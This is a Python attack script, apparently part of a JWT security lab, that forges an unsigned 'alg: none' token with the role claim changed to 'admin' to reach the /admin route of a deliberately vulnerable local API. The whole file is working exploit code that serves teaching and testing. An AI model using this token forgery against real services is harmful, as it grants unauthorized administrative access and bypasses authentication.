"""
attack_3_privilege_escalation.py

Attack 3: Privilege escalation via role-claim tampering.

Steps:
  1. Log in as the regular user "alice" (role=user) to confirm GET
     /admin is forbidden with a normal user token.
  2. Forge a new token (using the alg "none" trick, so no secret is
     even needed) with "role" changed to "admin".
  3. Use the forged token to access GET /admin successfully.

This combines the alg=none forgery with tampering the "role" claim,
proving the server trusts the role claim from the token payload
without any further server-side authorization check.

Run the API first:
    python app_vulnerable.py

Then:
    python attack_3_privilege_escalation.py
"""

import base64
import json

import os

import requests

# Target defaults to the vulnerable API (5050). For the secure API:
#   TARGET_URL=http://127.0.0.1:5051 python <script>
BASE_URL = os.environ.get("TARGET_URL", "http://127.0.0.1:5050")


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def build_alg_none_token(payload: dict) -> str:
    header = {"alg": "none", "typ": "JWT"}
    header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    return f"{header_b64}.{payload_b64}."


def main():
    print("=== Attack 3: Privilege escalation via role tampering ===\n")

    print("[*] Step 1: logging in as regular user 'alice'")
    resp = requests.post(
        f"{BASE_URL}/login",
        json={"username": "alice", "password": "alice123"},
    )
    print(f"    POST /login -> status {resp.status_code}")
    print(f"    body: {resp.text}")
    real_token = resp.json().get("token") or resp.json().get("access_token")

    print("\n[*] Step 2: confirming the real user token CANNOT access /admin")
    resp = requests.get(
        f"{BASE_URL}/admin",
        headers={"Authorization": f"Bearer {real_token}"},
    )
    print(f"    GET /admin (as alice/user) -> status {resp.status_code}")
    print(f"    body: {resp.text}")

    print("\n[*] Step 3: forging a token with role tampered to 'admin'")
    forged_payload = {"sub": "alice", "username": "alice", "role": "admin"}
    forged_token = build_alg_none_token(forged_payload)
    print(f"    forged payload: {forged_payload}")
    print(f"    forged token: {forged_token}")

    print("\n[*] Step 4: accessing GET /admin with the forged token")
    resp = requests.get(
        f"{BASE_URL}/admin",
        headers={"Authorization": f"Bearer {forged_token}"},
    )
    print(f"    GET /admin (forged role=admin) -> status {resp.status_code}")
    print(f"    body: {resp.text}")

    print()
    if resp.status_code == 200:
        print("[+] SUCCESS: privilege escalation to admin succeeded.")
    else:
        print("[-] FAILED: server rejected the forged admin token.")


if __name__ == "__main__":
    main()
